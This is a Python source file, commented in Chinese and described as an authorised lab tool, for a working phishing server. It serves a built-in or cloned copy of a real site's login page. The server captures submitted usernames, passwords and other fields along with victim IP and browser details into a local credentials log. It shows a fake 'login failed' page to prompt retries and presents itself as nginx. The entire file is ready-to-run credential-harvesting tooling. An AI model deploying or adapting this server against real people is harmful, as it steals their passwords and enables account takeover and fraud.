#!/usr/bin/env python3
"""
授权实验用钓鱼页面服务。

- 监听 HTTP/HTTPS
- 若 run/active_clone.json 指定了克隆站点，则优先服务该静态克隆
- 否则返回内置 phishing/index.html
- POST /login（内置页）和 /clone/capture（克隆页）都会把字段写入
  logs/credentials.log（JSON Lines）
- 仅在本机记录，不向外部发送任何数据

默认监听 80/443（需要 root）。本地测试可用：
    python3 phish_server.py --http-port 8080 --no-https
"""
import argparse
import datetime
import http.server
import json
import mimetypes
import os
import ssl
import sys
import threading
import urllib.parse

import clone_store

LAB_DIR = os.path.dirname(os.path.abspath(__file__))
INDEX_FILE = os.path.join(LAB_DIR, "phishing", "index.html")
LOG_DIR = os.path.join(LAB_DIR, "logs")
CRED_FILE = os.path.join(LOG_DIR, "credentials.log")
ACCESS_FILE = os.path.join(LOG_DIR, "access.log")
CERT_FILE = os.path.join(LAB_DIR, "certs", "cert.pem")
KEY_FILE = os.path.join(LAB_DIR, "certs", "key.pem")

USER_KEYS = (
    "username", "user", "email", "account", "phone", "login", "uname",
    "userid", "userid", "mobile", "name",
)
PASS_KEYS = (
    "password", "passwd", "pwd", "pass", "passcode", "password1", "userpass",
)

FAIL_PAGE = """<!DOCTYPE html>
<html lang="zh-CN"><head><meta charset="utf-8">
<title>登录失败</title>
<style>
body{font-family:Arial,"Microsoft YaHei",sans-serif;background:#f5f6f7;display:flex;
align-items:center;justify-content:center;height:100vh;margin:0}
.box{background:#fff;padding:40px 48px;border-radius:12px;box-shadow:0 10px 40px rgba(0,0,0,.08);
text-align:center;max-width:420px}
h2{font-size:20px;margin:0 0 12px;color:#222}p{color:#666;font-size:14px;margin:8px 0 22px}
a{display:inline-block;padding:10px 26px;background:#4e6ef2;color:#fff;text-decoration:none;
border-radius:8px;font-size:14px}a:hover{background:#3d5be0}
</style></head>
<body><div class="box">
<h2>登录失败</h2>
<p>账号或密码错误，请返回重试。</p>
<a href="/">返回首页</a>
</div></body></html>"""


def _append(path, line):
    try:
        with open(path, "a", encoding="utf-8", errors="replace") as f:
            f.write(line.rstrip("\n") + "\n")
    except OSError as exc:
        print(f"[!] 写日志失败 {path}: {exc}", file=sys.stderr)


def _pick_field(fields, keys):
    lowered = {str(key).lower(): value for key, value in fields.items()}
    for key in keys:
        if key.lower() in lowered:
            value = lowered[key.lower()]
            if isinstance(value, str) and value:
                return value
    return ""


def _clean_fields(fields):
    cleaned = {}
    if not isinstance(fields, dict):
        return cleaned
    for index, (key, value) in enumerate(fields.items()):
        if index >= 50:
            break
        key = str(key)[:200]
        if isinstance(value, list):
            value = value[0] if value else ""
        if not isinstance(value, str):
            value = str(value)
        cleaned[key] = value[:2000]
    return cleaned


def _content_type(path):
    ctype = mimetypes.guess_type(path)[0] or "application/octet-stream"
    if ctype.startswith("text/") or ctype in (
        "application/javascript",
        "application/json",
        "application/xml",
    ):
        ctype += "; charset=utf-8"
    return ctype


class Handler(http.server.BaseHTTPRequestHandler):
    server_version = "nginx"
    sys_version = ""
    protocol_version = "HTTP/1.1"

    def _send(self, code, body, content_type="text/html; charset=utf-8", extra_headers=None):
        if isinstance(body, str):
            body = body.encode("utf-8")
        try:
            self.send_response(code)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.send_header("X-Content-Type-Options", "nosniff")
            for key, value in (extra_headers or {}).items():
                self.send_header(key, value)
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def _send_json(self, obj, code=200):
        data = json.dumps(obj, ensure_ascii=False).encode("utf-8")
        self._send(code, data, "application/json; charset=utf-8")

    def _send_file(self, path):
        try:
            with open(path, "rb") as f:
                body = f.read()
        except OSError:
            self._send(404, "Not Found", "text/plain; charset=utf-8")
            return
        self._send(200, body, _content_type(path))

    def _active_dir(self):
        active = clone_store.get_active_clone()
        if not active:
            return None, None
        return active, clone_store.get_clone_dir(active)

    def do_GET(self):
        path = urllib.parse.urlparse(self.path).path

        if path == "/favicon.ico":
            active, clone_dir = self._active_dir()
            if clone_dir:
                favicon = clone_store.safe_join(clone_dir, "favicon.ico")
                if favicon and os.path.isfile(favicon):
                    self._send_file(favicon)
                    return
            self._send(204, b"", "image/x-icon")
            return

        active, clone_dir = self._active_dir()
        if active and clone_dir:
            rel = urllib.parse.unquote(path)
            if not rel or rel.endswith("/"):
                rel += "index.html"
            target = clone_store.safe_join(clone_dir, rel)
            if target and os.path.isfile(target):
                self._send_file(target)
                return
            # SPA/前端路由回退到 index.html
            if not os.path.splitext(rel)[1]:
                index = os.path.join(clone_dir, "index.html")
                if os.path.isfile(index):
                    self._send_file(index)
                    return
            self._send(404, "Not Found", "text/plain; charset=utf-8")
            return

        try:
            with open(INDEX_FILE, "rb") as f:
                body = f.read()
        except OSError:
            self._send(500, "index.html missing")
            return
        self._send(200, body)

    def do_HEAD(self):
        self._send(200, b"", "text/html; charset=utf-8")

    def _read_body(self):
        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = 0
        return self.rfile.read(length) if length > 0 else b""

    def _record_credentials(self, fields, page="", is_json=False):
        active = clone_store.get_active_clone() or {}
        record = {
            "time": datetime.datetime.now().astimezone().isoformat(timespec="seconds"),
            "client_ip": self.client_address[0],
            "host": self.headers.get("Host", ""),
            "user_agent": self.headers.get("User-Agent", ""),
            "referer": self.headers.get("Referer", ""),
            "clone_id": active.get("id", ""),
            "source_domain": active.get("domain", ""),
            "page": page,
            "username": _pick_field(fields, USER_KEYS),
            "password": _pick_field(fields, PASS_KEYS),
            "fields": fields,
        }
        _append(CRED_FILE, json.dumps(record, ensure_ascii=False))

    def do_POST(self):
        path = urllib.parse.urlparse(self.path).path
        raw = self._read_body()
        content_type = (self.headers.get("Content-Type") or "").lower()

        if path == "/clone/capture":
            fields = {}
            page = ""
            is_json = "application/json" in content_type
            if is_json:
                try:
                    payload = json.loads(raw.decode("utf-8", "replace") or "{}")
                except json.JSONDecodeError:
                    payload = {}
                if isinstance(payload, dict):
                    page = str(payload.get("page", ""))[:1000]
                    fields = _clean_fields(payload.get("fields", {}))
            else:
                text = raw.decode("utf-8", "replace")
                params = urllib.parse.parse_qs(text, keep_blank_values=True)
                fields = _clean_fields({key: values[0] if values else "" for key, values in params.items()})
            self._record_credentials(fields, page=page, is_json=is_json)
            if is_json:
                self._send_json({"ok": True})
            else:
                self._send(200, FAIL_PAGE)
            return

        if path != "/login":
            self._send(404, "Not Found", "text/plain; charset=utf-8")
            return

        text = raw.decode("utf-8", "replace")
        params = urllib.parse.parse_qs(text, keep_blank_values=True)
        fields = _clean_fields({key: values[0] if values else "" for key, values in params.items()})
        self._record_credentials(fields)
        self._send(200, FAIL_PAGE)

    def log_message(self, fmt, *args):
        stamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            message = fmt % args
        except Exception:
            message = str(fmt)
        line = f"{stamp} {self.client_address[0]} {message}"
        _append(ACCESS_FILE, line)
        print(line, file=sys.stderr)


class ReusableHTTPServer(http.server.ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True


def serve_https(bind_addr, port):
    try:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(CERT_FILE, KEY_FILE)
        httpd = ReusableHTTPServer((bind_addr, port), Handler)
        httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
        print(f"[+] HTTPS 监听 {bind_addr}:{port} (自签名证书)", flush=True)
        httpd.serve_forever()
    except Exception as exc:
        print(f"[!] HTTPS 未启动: {exc}", file=sys.stderr, flush=True)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--bind", default="0.0.0.0")
    parser.add_argument("--http-port", type=int, default=80)
    parser.add_argument("--https-port", type=int, default=443)
    parser.add_argument("--no-https", action="store_true")
    args = parser.parse_args()

    os.makedirs(LOG_DIR, exist_ok=True)
    for path in (CRED_FILE, ACCESS_FILE):
        try:
            fd = os.open(path, os.O_CREAT | os.O_APPEND | os.O_WRONLY, 0o644)
            os.close(fd)
        except OSError:
            pass

    if not args.no_https and os.path.isfile(CERT_FILE) and os.path.isfile(KEY_FILE):
        threading.Thread(
            target=serve_https, args=(args.bind, args.https_port), daemon=True
        ).start()
    elif not args.no_https:
        print("[i] 未找到 certs/cert.pem，跳过 HTTPS（只监听 HTTP）", file=sys.stderr)

    httpd = ReusableHTTPServer((args.bind, args.http_port), Handler)
    print(f"[+] HTTP 监听 {args.bind}:{args.http_port}", flush=True)
    active = clone_store.get_active_clone()
    if active:
        print(f"[+] 当前克隆: {active.get('domain')} ({active.get('id')})", flush=True)
    else:
        print(f"[+] 当前页面: 内置 {INDEX_FILE}", flush=True)
    print(f"[+] 凭据日志: {CRED_FILE}", flush=True)
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\n[+] 停止", flush=True)


if __name__ == "__main__":
    main()
